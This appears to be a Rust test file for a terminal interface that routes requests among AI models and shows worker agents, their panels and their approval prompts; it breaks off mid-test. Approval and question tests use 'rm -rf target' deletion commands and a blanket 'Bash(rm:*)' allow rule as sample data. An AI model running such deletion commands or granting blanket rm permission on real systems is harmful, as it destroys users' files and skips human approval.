use super::*;
use crate::render::look_tests::sgr::*;

pub(super) fn full_app() -> App {
    let mut a = app();
    a.fullscreen = true;
    a.git = Some("main ±3".into());
    a.providers = vec![crate::app::screen_state::ProviderChip { shared: None, name: "codex".into(), used: Some(71), window: None, other: None, cooling: None, via: None, credit: None }];
    a.show("one\ntwo\nthree");
    a
}

#[test]
fn full_screen_is_the_header_on_top_the_chat_beside_the_panel_and_the_box_at_the_bottom() {
    let a = full_app();
    let (f, pane) = render_full(&a, 140, 40, Instant::now(), OFF);
    assert_eq!(f.rows.len(), 40);
    assert!(f.rows.iter().all(|r| display_width(r) < 140), "no row reaches the last column");
    assert!(f.rows[0].starts_with("KAEL ── /nonexistent ── main ±3 ─") && f.rows[0].ends_with("─ auto"), "{}", f.rows[0]);
    let cw = chat_width(140);
    assert_eq!(f.rows[pane], format!("{:cw$} ┊ ", "three"));
    assert!(f.rows[1].contains(" ┊ ") && f.rows[2].ends_with(" ┊ THIS TURN ────────────────────────"), "{}", f.rows[2]);
    assert!(!f.rows.join("\n").contains("Router"));
    let (row, col) = f.cursor.unwrap_or_default();
    assert_eq!(row, pane + 1);
    assert_eq!(col, 2);
    assert!(f.rows[row].contains("ask anything"), "{}", f.rows[row]);
    assert!(f.rows[39].starts_with("EDIT   auto") && f.rows[39].ends_with("[?] keys"), "{}", f.rows[39]);
}

#[test]
fn the_frame_names_the_chat_and_the_panel_as_panes_only_while_they_stand_side_by_side() {
    use crate::views::screen_selection::Pane;
    let mut a = full_app();
    let (f, pane) = render_full(&a, 140, 40, Instant::now(), OFF);
    let cw = chat_width(140);
    assert_eq!(f.panes, [Pane { top: 1, bottom: pane + 1, left: 0, right: cw }, Pane { top: 1, bottom: pane + 1, left: cw + 3, right: usize::MAX }]);
    for row in &f.rows[1..=pane] {
        assert_eq!(crate::render::strip_ansi(row).chars().skip(cw).take(3).collect::<String>(), " ┊ ", "{row}");
    }
    let (narrow, _) = render_full(&a, 90, 40, Instant::now(), OFF);
    assert!(narrow.panes.is_empty(), "one column of text");
    a.sheet = Some(crate::app::screen_state::OpenSheet::new("a sheet over the screen"));
    let (covered, _) = render_full(&a, 140, 40, Instant::now(), OFF);
    assert!(covered.panes.is_empty(), "a sheet covers both");
}

#[test]
fn the_answer_being_written_is_drawn_in_the_chat_until_it_is_committed() {
    let mut a = full_app();
    a.live_answer = Some("Hel".into());
    let (f, _) = render_full(&a, 140, 40, Instant::now(), OFF);
    assert!(f.rows.join("\n").contains("Hel"));
    a.show(&(1..=30).map(|i| format!("l{i}")).collect::<Vec<_>>().join("\n"));
    a.transcript.scroll_by(5, 10);
    let (f, _) = render_full(&a, 140, 40, Instant::now(), OFF);
    assert!(!f.rows.join("\n").contains("Hel"));
    a.transcript.to_end();
    a.live_answer = None;
    let (f, _) = render_full(&a, 140, 40, Instant::now(), OFF);
    assert!(!f.rows.join("\n").contains("Hel"));
}

#[test]
fn full_screen_survives_a_terminal_shorter_than_the_live_area() {
    let mut a = full_app();
    a.on_front(FrontMsg::TurnStarted);
    for height in [1, 3, 5, 8] {
        let (f, _) = render_full(&a, 120, height, Instant::now(), OFF);
        assert_eq!(f.rows.len(), height, "height {height}");
        if let Some((r, _)) = f.cursor {
            assert!(r < height);
        }
    }
}

#[test]
fn page_up_scrolls_the_chat_back_and_new_output_leaves_the_view_alone() {
    let mut a = full_app();
    a.show(&(0..60).map(|i| format!("line {i}")).collect::<Vec<_>>().join("\n"));
    let (f, pane) = render_full(&a, 140, 30, Instant::now(), OFF);
    a.pane_rows = pane;
    assert!(f.rows[pane].contains("line 59"));
    a.on_key(KeyEvent::new(KeyCode::PageUp, KeyModifiers::NONE), Instant::now());
    assert_eq!(a.transcript.scrolled(), 0, "the view glides: nothing moves until a frame steps it");
    a.step_scroll();
    assert!(a.transcript.scrolled() > 0 && a.scroll_pending > 0, "one frame moves part of the way");
    while a.scroll_pending != 0 {
        a.step_scroll();
    }
    assert_eq!(a.transcript.scrolled(), pane - 2, "it lands exactly a page back");
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    assert!(!f.rows[pane].contains("line 59"), "{}", f.rows[pane]);
    a.show("a new line");
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    assert!(!f.rows.join("\n").contains("a new line"), "the view stays where it was");
    a.on_key(KeyEvent::new(KeyCode::End, KeyModifiers::CONTROL), Instant::now());
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    assert!(f.rows[pane].contains("a new line"));
}

#[test]
fn before_the_first_message_the_pane_shows_a_calm_welcome_with_things_to_try() {
    let a = full_app();
    let (f, pane) = render_full(&a, 100, 30, Instant::now(), OFF);
    let rows = &f.rows;
    let title = rows.iter().position(|r| r == "       What are we working on?").unwrap_or_else(|| panic!("{rows:#?}"));
    assert!(rows[title + 2].starts_with("       Each request goes to the model that fits it."), "{}", rows[title + 2]);
    let try_row = rows.iter().position(|r| r.starts_with("       TRY ─")).unwrap_or(usize::MAX);
    assert!(try_row > title && try_row < pane, "{rows:#?}");
    assert!(rows[try_row + 1].starts_with("       › ") && rows[try_row + 3].contains("› /resume   pick up a saved session"), "{rows:#?}");
    assert_eq!(rows[pane], "three", "what the session printed still sits above the box");
    assert!(rows.iter().all(|r| display_width(r) < 100));
    let (on, _) = render_full(&a, 100, 30, Instant::now(), ON);
    assert!(on.rows.iter().any(|r| strip_ansi(r).contains("What are we working on?") && r.contains("\x1b[1m")));
    let mut sent = full_app();
    sent.sent = 1;
    assert!(!render_full(&sent, 100, 30, Instant::now(), OFF).0.rows.join("\n").contains("What are we working on?"));
    let mut busy = full_app();
    busy.on_front(FrontMsg::TurnStarted);
    assert!(!render_full(&busy, 100, 30, Instant::now(), OFF).0.rows.join("\n").contains("What are we working on?"));
    assert!(!render_full(&a, 100, 12, Instant::now(), OFF).0.rows.join("\n").contains("What are we working on?"));
}

#[test]
fn the_answer_being_written_sits_under_the_model_that_writes_it() {
    let mut a = full_app();
    a.on_front(FrontMsg::TurnStarted);
    a.on_front(FrontMsg::Label("codex · gpt-6.1-sol".into()));
    a.live_answer = Some("FSEvents batches changes.".into());
    let (f, _) = render_full(&a, 100, 30, Instant::now(), OFF);
    assert!(f.rows.iter().any(|r| r == "codex  FSEvents batches changes."), "{:#?}", f.rows);
}

pub(super) fn team_app() -> App {
    use crate::app::screen_state::{ProviderChip, WorkerChip};
    let mut a = full_app();
    a.session_name = Some("Importer retries".into());
    a.context = Some(21);
    a.context_tokens = Some(41_203);
    a.providers = vec![
        ProviderChip { shared: None, name: "claude".into(), used: Some(42), window: None, other: None, cooling: None, via: None, credit: None },
        ProviderChip { shared: None, name: "codex".into(), used: Some(18), window: None, other: None, cooling: None, via: None, credit: None },
        ProviderChip { shared: None, name: "agy".into(), used: Some(7), window: None, other: None, cooling: None, via: None, credit: None },
    ];
    let wk = |id: &str, provider: &str, running: bool, age_ms: u64, activity: Option<&str>| WorkerChip {
        id: id.into(),
        provider: provider.into(),
        model: String::new(),
        running,
        age_ms,
        tools: 0,
        activity: activity.map(String::from),
        ..Default::default()
    };
    a.workers = vec![wk("w1", "codex", true, 42_000, Some("cargo test importer")), wk("w2", "agy", true, 38_000, None), wk("w0", "codex", false, 90_000, None)];
    a.on_front(FrontMsg::TurnStarted);
    a.on_front(FrontMsg::Label("claude · opus".into()));
    a
}

/// The panel column of a wide frame: what stands right of the dashed rule.
pub(super) fn panel_of(f: &Frame) -> Vec<String> {
    f.rows.iter().filter_map(|r| r.split_once(" ┊ ").map(|(_, p)| p.trim_end().to_string())).collect()
}

#[test]
fn the_side_panel_shows_the_last_turn_its_plans_and_context() {
    let mut a = full_app();
    a.context = Some(21);
    a.last_turn = Some(crate::render::SummaryFacts {
        ok: true,
        provider: "codex".into(),
        model: "gpt-6.1-sol".into(),
        elapsed_ms: 38_000,
        in_tokens: 41_000,
        cached_tokens: 35_260,
        out_tokens: 1_200,
        plan: Some(("codex".into(), "5h".into(), 0.71)),
        ..Default::default()
    });
    a.last_route = Some(crate::render::RouteFacts {
        provider: "codex".into(),
        model: "gpt-6.1-sol".into(),
        reason: "task: hard_debug (0.91) → codex gpt-6.1-sol; first turn".into(),
        ..Default::default()
    });
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    let panel = panel_of(&f);
    let expected = [
        "",
        "THIS TURN ────────────────────────",
        "codex gpt-6.1-sol",
        "hard debug · 91% sure",
        "first turn",
        "",
        "time    38s",
        "tokens  41K in · 1.2K out",
        "cache   86% read",
        "plan    71% of codex 5h",
        "",
        "PLANS ────────────────────────────",
        "codex   ●●●●●●●○○○  71%",
        "",
        "CONTEXT ────────────────────── 21%",
        "●●○○○○○○○○",
        "",
        "/why shows the whole decision",
    ];
    assert_eq!(&panel[..expected.len()], &expected, "{panel:#?}");
    assert!(panel[expected.len()..].iter().all(String::is_empty));
    assert!(f.rows.iter().all(|r| display_width(r) < 140));
}

#[test]
fn the_side_panel_shows_the_team_while_workers_are_open() {
    let a = team_app();
    let (f, pane) = render_full(&a, 140, 30, Instant::now(), OFF);
    let panel = panel_of(&f);
    let expected = [
        "",
        "Importer retries",
        "opus · 3 workers",
        "",
        "TEAM ────────────────────── 2 LIVE",
        "● planner     claude    0:00",
        "▶ w1 codex              0:42",
        "  └ cargo test importer",
        "▶ w2 agy                0:38",
        "◆ w0 codex              done",
        "",
        "PLANS ────────────────────────────",
        "claude  ●●●●○○○○○○  42%",
    ];
    assert_eq!(&panel[..expected.len()], &expected, "{panel:#?}");
    assert!(panel.contains(&"CONTEXT ────────────────────── 21%".to_string()) && panel.contains(&"41,203 tokens".to_string()), "{panel:#?}");
    assert!(!f.rows[pane + 1..].join("\n").contains("Workers"));
    let mut a = a;
    a.screen_rows = f.rows.clone();
    let row = f.rows.iter().position(|r| r.contains("▶ w1 codex")).unwrap_or_default();
    let col = display_width(&f.rows[row][..f.rows[row].find("w1").unwrap_or_default()]);
    a.on_mouse(crossterm::event::MouseEvent { kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left), column: col as u16, row: row as u16, modifiers: KeyModifiers::NONE }, Instant::now());
    a.on_mouse(crossterm::event::MouseEvent { kind: crossterm::event::MouseEventKind::Up(crossterm::event::MouseButton::Left), column: col as u16, row: row as u16, modifiers: KeyModifiers::NONE }, Instant::now());
    assert_eq!(a.worker_view.as_ref().map(|v| v.id.as_str()), Some("w1"));
}

#[test]
fn under_110_columns_the_panel_folds_into_a_team_strip_and_a_plans_strip() {
    let a = team_app();
    let (f, pane) = render_full(&a, 80, 36, Instant::now(), OFF);
    assert_eq!(f.rows.len(), 36);
    assert!(!f.rows.join("\n").contains('┊'));
    assert_eq!(f.rows[1], format!("● opus 0:00   ▶ w1 0:42   ▶ w2 0:38   ◆ w0{}[←] workers", " ".repeat(26)));
    assert_eq!(f.rows[2], "┄".repeat(79));
    let at = f.rows.iter().position(|r| r == "claude 42%   codex 18%   agy 7%").expect("plans strip");
    assert_eq!(f.rows[at - 1], "┄".repeat(79));
    assert_eq!(at, 2 + pane + 2);
    assert!(f.rows[at + 1].starts_with("  ● thinking  ●●●○○"), "the working row sits right under the plans: {:?}", f.rows[at + 1]);
    assert!(f.rows[at + 2].starts_with("› type to queue"), "then the input: {:?}", f.rows[at + 2]);
    assert_eq!(f.cursor.map(|c| c.0), Some(at + 2));
    let (short, _) = render_full(&a, 80, 12, Instant::now(), OFF);
    assert!(!short.rows.join("\n").contains("claude 42%   codex"));
    assert!(!short.rows.join("\n").contains("▶ w1 0:42"));
    assert!(f.rows.iter().all(|r| display_width(r) < 80));
}

#[test]
fn the_panel_and_strips_are_plain_without_colour_and_coloured_with_it() {
    let a = team_app();
    for cols in [80, 140] {
        let (off, _) = render_full(&a, cols, 30, Instant::now(), OFF);
        assert!(!off.rows.join("").contains('\x1b'), "{cols}");
        let (on, _) = render_full(&a, cols, 30, Instant::now(), ON);
        assert!(on.rows.iter().all(|r| display_width(r) < cols), "{cols}");
        let on = on.rows.join("\n");
        assert!(on.contains(&format!("{DECIDE}◆")), "a worker ready to review is amber at {cols}: {on:?}");
        assert!(on.contains(&format!("{INK}▶")), "a running worker is ink at {cols}: {on:?}");
        assert!(on.contains(RULE), "rules are in the rule colour at {cols}");
    }
}

#[test]
fn the_team_strips_and_the_panel_fit_every_width_with_and_without_colour() {
    let a = team_app();
    for w in [10, 15, 20, 21, 30, 40, 41, 60, 79, 109, 110, 111, 140] {
        for style in [OFF, ON] {
            let (f, _) = render_full(&a, w, 30, Instant::now(), style);
            assert_eq!(f.rows.len(), 30, "{w}");
            for r in &f.rows {
                assert!(display_width(r) < w.max(2), "a row reaches the last column at {w}: {:?}", strip_ansi(r));
                if !style.enabled {
                    assert!(!r.contains('\x1b'), "{r:?}");
                }
            }
        }
    }
    let (wide, _) = render_full(&a, 110, 30, Instant::now(), OFF);
    assert!(wide.rows.iter().any(|r| r.contains(" ┊ ") && r.contains("▶ w1 codex")), "{:#?}", wide.rows);
    let (narrow, _) = render_full(&a, 109, 30, Instant::now(), OFF);
    assert!(!narrow.rows.join("\n").contains('┊') && narrow.rows[1].starts_with("● opus 0:00   ▶ w1 0:42"), "{:#?}", narrow.rows);
    let (tight, _) = render_full(&a, 40, 30, Instant::now(), OFF);
    assert!(tight.rows[1].starts_with("● opus 0:00") && tight.rows[1].ends_with("[←] workers"), "{:?}", tight.rows[1]);
}

#[test]
fn the_full_screen_draws_in_the_light_palette_and_at_256_colours() {
    use crate::render::look::{DARK, LIGHT};
    use crate::render::look_tests::test_look::under;
    use crate::render::ColorDepth;
    let a = team_app();
    let draw = |depth, palette| under(depth, palette, || render_full(&a, 140, 30, Instant::now(), ON).0.rows.join("\n"));
    let dark = draw(ColorDepth::TrueColor, DARK);
    assert!(dark.contains(INK) && !dark.contains(LIGHT_INK));
    let plain = strip_ansi(&dark);
    let light = draw(ColorDepth::TrueColor, LIGHT);
    assert_eq!(strip_ansi(&light), plain, "the light palette changes colours, never the text");
    assert!(light.contains(LIGHT_INK) && !light.contains(INK), "light ink, never the dark one");
    assert!(light.contains("\x1b[38;2;138;90;0m◆"), "a worker ready to review is the light amber");
    let foreign = crate::render::look_tests::colours_outside(&light, LIGHT);
    assert!(foreign.is_empty(), "every colour on the light screen is a light role: {foreign:?}");
    for palette in [DARK, LIGHT] {
        let deep = draw(ColorDepth::Ansi256, palette);
        assert_eq!(strip_ansi(&deep), plain);
        assert!(deep.contains("\x1b[38;5;") && !deep.contains("38;2;") && !deep.contains("48;2;"), "256 colours only: {deep:?}");
    }
}

#[test]
fn the_worker_view_keeps_working_beside_the_panel() {
    let mut a = team_app();
    a.worker_view = Some(crate::app::screen_state::WorkerView { id: "w1".into(), steps: Vec::new(), scroll: 0, question: None, stop_asked: None });
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    assert!(f.rows[1].starts_with("w1 · codex ─") && f.rows[1].contains(" ┊ "), "{}", f.rows[1]);
    let (f, _) = render_full(&a, 80, 30, Instant::now(), OFF);
    assert!(f.rows.iter().any(|r| r.starts_with("w1 · codex ─")));
}

#[test]
fn while_a_worker_is_watched_the_working_row_offers_ctrl_c_since_esc_goes_back() {
    let mut a = team_app();
    a.working = Some(crate::app::screen_state::Working { label: "claude · opus".into(), activity: None, started: Instant::now() });
    let joined = |a: &App| render_full(a, 100, 30, Instant::now(), OFF).0.rows.join("\n");
    assert!(joined(&a).contains("[esc] stop"));
    a.worker_view = Some(crate::app::screen_state::WorkerView { id: "w1".into(), steps: Vec::new(), scroll: 0, question: None, stop_asked: None });
    let f = joined(&a);
    assert!(f.contains("[ctrl c] stop") && !f.contains("[esc] stop"), "{f}");
    assert!(f.contains("[esc] back"), "{f}");
}

#[test]
fn an_open_sheet_is_a_centred_box_over_the_screen_and_closing_it_puts_the_screen_back() {
    let mut a = full_app();
    let before = render_full(&a, 100, 30, Instant::now(), OFF).0;
    a.sheet = Some(crate::app::screen_state::OpenSheet::new("━━ COST THIS SESSION ─────────────\n\nmodel    turns\nclaude   2\n┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄┄"));
    let (f, _) = render_full(&a, 100, 30, Instant::now(), OFF);
    assert_eq!(f.rows.len(), 30);
    assert_eq!(f.cursor, None, "no cursor while the sheet is up");
    let top = f.rows.iter().position(|r| r.contains("━━ COST THIS SESSION")).expect("drawn");
    assert!(top > 5 && top < 20, "centred: {top}");
    assert!(f.rows[top + 5].contains("[esc] close"), "{:#?}", f.rows);
    assert!(f.rows.iter().all(|r| display_width(r) < 100));
    assert!(!f.rows.join("\n").contains("ask anything"), "the screen behind is out of sight");
    a.sheet = None;
    assert_eq!(render_full(&a, 100, 30, Instant::now(), OFF).0, before);
}

fn huge_approval(a: &mut App) {
    let (reply, _answer) = tokio::sync::oneshot::channel();
    a.on_front(FrontMsg::Approval(Box::new(ApprovalAsk {
        tool: "Bash".into(),
        notes: vec!["n".repeat(300), "second note".into()],
        lines: (0..40).map(|i| format!("{i}: rm -rf target/{i}")).collect(),
        always: Some("Bash(rm:*)".into()),
        note: Some("x".repeat(300)),
        reply,
    })));
}

#[test]
fn a_card_taller_than_the_screen_keeps_its_title_the_start_of_the_command_and_its_choices() {
    let mut a = full_app();
    huge_approval(&mut a);
    for height in [24, 12, 8] {
        let (f, _) = render_full(&a, 80, height, Instant::now(), OFF);
        assert_eq!(f.rows.len(), height);
        let text = f.rows.join("\n");
        assert!(text.contains("ALLOW THIS COMMAND?"), "{height}: {text}");
        assert!(text.contains("$ 0: rm -rf target/0"), "{height}: {text}");
        assert!(text.contains("[y] Allow once"), "{height}: {text}");
    }
    let (f, _) = render_full(&a, 80, 24, Instant::now(), OFF);
    assert!(f.rows.join("\n").contains("more lines · pgup/pgdn to scroll"), "the rest scrolls");
}

#[test]
fn a_long_confirm_and_the_menu_keep_their_tops_on_a_short_screen() {
    let mut a = full_app();
    let (reply, _answer) = std::sync::mpsc::channel();
    a.on_front(FrontMsg::Confirm { question: "Revert these files? ".repeat(30), reply });
    let (f, _) = render_full(&a, 80, 8, Instant::now(), OFF);
    assert!(f.rows.iter().any(|r| r.starts_with("── CONFIRM")), "{:#?}", f.rows);
    assert!(f.rows.iter().any(|r| r.contains("[y] Yes")), "{:#?}", f.rows);
    a.confirm = None;
    typed(&mut a, "/");
    let (f, _) = render_full(&a, 140, 10, Instant::now(), OFF);
    assert!(f.rows.iter().any(|r| r.starts_with("━━ COMMANDS")), "{:#?}", f.rows);
    assert!(f.rows.iter().any(|r| r.starts_with("▸ ")), "the selected row stays: {:#?}", f.rows);
    let (row, _) = f.cursor.expect("the cursor is in the box");
    assert!(row < 10);
}

#[test]
fn inline_the_live_area_is_never_taller_than_the_terminal() {
    let mut a = app();
    huge_approval(&mut a);
    for height in [10, 16, 30] {
        let f = render_within(&a, 80, height, Instant::now(), OFF);
        assert!(f.rows.len() <= height - INLINE_MARGIN, "{height}: {}", f.rows.len());
        assert!(f.rows.iter().any(|r| r.contains("ALLOW THIS COMMAND?")), "{height}: {:#?}", f.rows);
        assert!(f.rows.iter().any(|r| r.contains("[y] Allow once")));
    }
    let mut b = app();
    typed(&mut b, "/");
    let f = render_within(&b, 80, 12, Instant::now(), OFF);
    assert!(f.rows.len() <= 10, "{:#?}", f.rows);
    let (row, _) = f.cursor.expect("cursor");
    assert!(row < f.rows.len());
    assert_eq!(render_within(&b, 80, 200, Instant::now(), OFF), render(&b, 80, Instant::now(), OFF), "a tall terminal changes nothing");
}

/// [`team_app`] with eight workers, six running and busy, and plans and context worth a warning.
fn crowded_team_app() -> App {
    let mut a = team_app();
    a.context = Some(85);
    a.context_tokens = None;
    a.workers = (0..8)
        .map(|i| crate::app::screen_state::WorkerChip { id: format!("w{i}"), provider: "codex".into(), model: String::new(), running: i < 6, age_ms: 10_000, tools: 0, activity: Some("cargo test".into()) , ..Default::default() })
        .collect();
    a
}

#[test]
fn a_short_panel_lets_the_team_give_way_so_plans_and_context_stay() {
    let a = crowded_team_app();
    let (f, pane) = render_full(&a, 140, 24, Instant::now(), OFF);
    let panel = panel_of(&f);
    assert!(panel.len() <= pane);
    let all = panel.join("\n");
    assert!(all.contains("PLANS") && all.contains("CONTEXT ────────────────────── 85%") && all.contains("compacts itself at 90%"), "{panel:#?}");
    assert!(all.contains("… and"), "the workers left out are counted: {panel:#?}");
    let (tall, _) = render_full(&a, 140, 60, Instant::now(), OFF);
    let tall = panel_of(&tall).join("\n");
    assert!(tall.contains("└ cargo test") && tall.contains("… and 2 more"), "{tall}");
    let (tiny, pane) = render_full(&a, 140, 12, Instant::now(), OFF);
    let tiny = panel_of(&tiny);
    assert!(tiny.len() <= pane);
    assert_eq!(tiny.iter().rev().find(|r| !r.is_empty()).map(String::as_str), Some("…"), "{tiny:#?}");
}

#[test]
fn the_team_strip_counts_the_workers_it_leaves_out_and_cuts_a_first_piece_too_wide() {
    let a = crowded_team_app();
    let (f, _) = render_full(&a, 80, 30, Instant::now(), OFF);
    assert!(f.rows[1].ends_with("+3") || f.rows[1].contains("   +"), "{:?}", f.rows[1]);
    assert!(display_width(&f.rows[1]) < 80);
    let mut wide = team_app();
    wide.on_front(FrontMsg::Label(format!("claude · {}", "x".repeat(500))));
    let (f, _) = render_full(&wide, 60, 30, Instant::now(), OFF);
    assert!(f.rows[1].starts_with("● xxx") && f.rows[1].contains('…') && f.rows[1].contains("   +3"), "{:?}", f.rows[1]);
    assert!(display_width(&f.rows[1]) < 60);
}

/// A team with a part per worker and every state a worker can be drawn in.
fn team_with_parts() -> App {
    use crate::app::screen_state::WorkerChip;
    use kael_orchestration::domain::worker_part::{Part, TakeOver, WorkerState};
    let mut a = full_app();
    a.session_name = Some("Importer retries".into());
    let wk = |id: &str, provider: &str, part: &str, state: WorkerState, age_ms: u64| WorkerChip {
        id: id.into(),
        provider: provider.into(),
        running: state.live(),
        age_ms,
        part: Part { title: part.into(), attempt: 1, took_over: None, asked: Vec::new() },
        state,
        ..Default::default()
    };
    let mut tests = wk("w7-1", "codex", "tests", WorkerState::Running, 90_000);
    tests.model = "gpt-5".into();
    tests.activity = Some("cargo test importer".into());
    tests.tools = 3;
    let mut failed = wk("w7-2", "agy", "docs", WorkerState::Failed, 41_000);
    failed.failure = Some("no docs folder found".into());
    let mut retry = wk("w7-3", "claude", "docs", WorkerState::Running, 5_000);
    retry.part = Part { title: "docs".into(), attempt: 2, took_over: Some(TakeOver { worker_id: "w7-2".into(), provider: "agy".into(), limit: false }), asked: Vec::new() };
    retry.tools = 1;
    a.workers = vec![tests, failed, retry, wk("w7-4", "codex", "examples", WorkerState::Starting, 1_000)];
    a.on_front(FrontMsg::TurnStarted);
    a.on_front(FrontMsg::Label("claude · opus".into()));
    a
}

#[test]
fn the_team_names_each_workers_part_and_state() {
    let a = team_with_parts();
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    let panel = panel_of(&f);
    let expected = [
        "",
        "Importer retries",
        "opus · 3 parts",
        "",
        "TEAM ────────────────────── 3 LIVE",
        "● planner     claude    0:00",
        "▶ w1 codex    tests     1:30",
        "  └ gpt-5 · cargo test importer",
        "✗ w2 agy      failed    0:41",
        "  └ no docs folder found",
        "▶ w3 claude   docs      0:05",
        "  └ try 2 · took over from w2 agy",
        "◌ w4 codex    starting",
        "  └ opening codex session",
    ];
    assert_eq!(&panel[..expected.len()], &expected, "{panel:#?}");
    let (on, _) = render_full(&a, 140, 30, Instant::now(), ON);
    assert!(on.rows.iter().any(|r| strip_ansi(r).contains("✗ w2 agy") && r.contains("\x1b[9m")));
    let (narrow, _) = render_full(&a, 80, 36, Instant::now(), OFF);
    let strip = narrow.rows.iter().find(|r| r.contains("● opus")).expect("team strip");
    assert!(strip.contains("▶ w1 1:30") && strip.contains("✗ w2") && strip.contains("◌ w4"), "{strip}");
    assert!(strip.ends_with("[←] workers"), "the strip says which key reaches the workers: {strip}");
}

#[test]
fn two_finished_workers_on_one_file_are_flagged_in_the_panel() {
    use kael_orchestration::domain::worker_part::WorkerState;
    let mut a = team_with_parts();
    for (i, w) in a.workers.iter_mut().enumerate() {
        if i != 1 {
            w.state = WorkerState::Done;
            w.running = false;
            w.files = vec!["docs/importer.md".into()];
        }
    }
    let panel = panel_of(&render_full(&a, 140, 30, Instant::now(), OFF).0);
    assert_eq!(&panel[..4], ["", "NEEDS YOU ────────────────────── 1", "◆ w1 and w3 and w4 both changed", "  docs/importer.md"], "it needs the person, so it stands first: {panel:#?}");
    assert!(panel.contains(&"◆ w1 codex    tests     done".to_string()), "{panel:#?}");
}

#[test]
fn the_stop_menu_sits_over_the_screen_with_its_own_keys() {
    let mut a = team_with_parts();
    a.on_key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE), Instant::now());
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    let text = f.rows.join("\n");
    assert!(text.contains("STOP") && text.contains("▸ stop this turn") && text.contains("3 workers lose unfinished work"), "{text}");
    assert!(text.contains("[esc] esc again stops the turn") && !text.contains("[esc] close"), "{text}");
    assert!(f.cursor.is_none());
}

#[test]
fn a_provider_cooling_down_shows_a_full_alert_meter_and_when_it_cools() {
    let mut a = full_app();
    a.providers = vec![
        crate::app::screen_state::ProviderChip { shared: None, name: "claude".into(), used: None, window: None, other: None, cooling: Some("1h 12m".into()), via: None, credit: None },
        crate::app::screen_state::ProviderChip { shared: None, name: "codex".into(), used: Some(27), window: None, other: None, cooling: None, via: None, credit: None },
    ];
    let panel = panel_of(&render_full(&a, 140, 30, Instant::now(), OFF).0);
    assert!(panel.contains(&"claude  ●●●●●●●●●● cools in 1h 12m".to_string()) && panel.contains(&"codex   ●●●○○○○○○○  27%".to_string()), "{panel:#?}");
    let (on, _) = render_full(&a, 140, 30, Instant::now(), ON);
    let lk = crate::render::look::Look::new(ON);
    assert!(on.rows.iter().any(|r| r.contains(&lk.alert("cools in 1h 12m"))), "in alert");
}

#[test]
fn this_turn_says_it_waits_for_you_while_a_card_is_up() {
    let mut a = full_app();
    a.on_front(FrontMsg::TurnStarted);
    a.on_front(FrontMsg::Label("claude · sonnet-5-5".into()));
    huge_approval(&mut a);
    let panel = panel_of(&render_full(&a, 140, 40, Instant::now(), OFF).0);
    assert_eq!(&panel[1..5], ["THIS TURN ────────────────────────", "claude sonnet-5-5", "", "◆ waiting for you · 0:00"], "{panel:#?}");
    let (on, _) = render_full(&a, 140, 40, Instant::now(), ON);
    let lk = crate::render::look::Look::new(ON);
    assert!(on.rows.iter().any(|r| r.contains(&lk.decide("◆ waiting for you · 0:00"))), "amber: the person decides");
}

#[test]
fn a_worker_waiting_on_a_question_says_so_in_the_panel_and_the_strip() {
    let mut a = team_app();
    a.workers[1].asks = Some(crate::app::screen_state::Asked { tool: "Bash".into(), detail: "rm -rf target".into(), answers_in_ms: None });
    let (f, _) = render_full(&a, 140, 30, Instant::now(), OFF);
    let panel = panel_of(&f);
    assert_eq!(&panel[..5], ["", "NEEDS YOU ────────────────────── 1", "? w2 agy asks · Bash", "  rm -rf target", "  ctrl t, then y or n"], "{panel:#?}");
    assert!(panel.contains(&"? w2 agy                0:38".to_string()), "its team row carries the same mark: {panel:#?}");
    let (narrow, _) = render_full(&a, 80, 36, Instant::now(), OFF);
    assert!(narrow.rows[1].contains("▶ w2 asks you"), "{:?}", narrow.rows[1]);
    assert!(narrow.rows[2].starts_with("? w2: asks · Bash rm -rf target") && narrow.rows[2].ends_with("[ctrl t] answer"), "{:?}", narrow.rows[2]);
    assert!(!narrow.rows[1].contains("[ctrl t]"), "one row carries the key: {:?}", narrow.rows[1]);
}

#[test]
fn needs_you_puts_the_question_whose_rules_answer_soonest_first_and_counts_down() {
    use crate::app::screen_state::Asked;
    let mut a = team_app();
    let ask = |detail: &str, ms: Option<u64>| Some(Asked { tool: "Bash".into(), detail: detail.into(), answers_in_ms: ms });
    a.workers[0].asks = ask("cargo publish --dry-run --allow-dirty --no-verify --registry crates-io", Some(31_000));
    a.workers[1].asks = ask("rm -rf target", Some(9_400));
    let (f, _) = render_full(&a, 140, 34, Instant::now(), OFF);
    let panel = panel_of(&f);
    let expected = [
        "",
        "NEEDS YOU ────────────────────── 2",
        "? w2 agy asks · Bash    no in 0:09",
        "  rm -rf target",
        "  ctrl t, then y or n",
        "? w1 codex asks · Bash  no in 0:31",
        "  cargo publish --dry-run…",
        "",
        "Importer retries",
    ];
    assert_eq!(&panel[..expected.len()], &expected, "the later one keeps to one row of what it runs: {panel:#?}");
    a.workers[1].provider = "antigravity".into();
    let panel = panel_of(&render_full(&a, 140, 34, Instant::now(), OFF).0);
    assert_eq!(panel[2], "? w2 asks · Bash        no in 0:09", "a long provider gives way to the tool, not the other way: {panel:#?}");
    a.workers[1].provider = "agy".into();
    a.workers[1].asks = ask("rm -rf target", Some(400));
    let panel = panel_of(&render_full(&a, 140, 34, Instant::now(), OFF).0);
    assert_eq!(panel[2], "? w2 agy asks · Bash", "under a second there is nothing left to count: {panel:#?}");
    a.workers[1].running = false;
    let panel = panel_of(&render_full(&a, 140, 34, Instant::now(), OFF).0);
    assert!(panel[2].starts_with("? w1 codex") && !panel.join("\n").contains("rm -rf"), "a question of a worker that stopped is gone: {panel:#?}");
    let (narrow, _) = render_full(&a, 80, 36, Instant::now(), OFF);
    assert!(narrow.rows[2].ends_with("no in 0:31 [ctrl t] answer"), "{:?}", narrow.rows[2]);
}

#[test]
fn needs_you_lists_four_and_counts_the_rest_and_shrinks_to_a_short_panel() {
    use crate::app::screen_state::{Asked, WorkerChip};
    let mut a = team_app();
    a.workers = (1..=7)
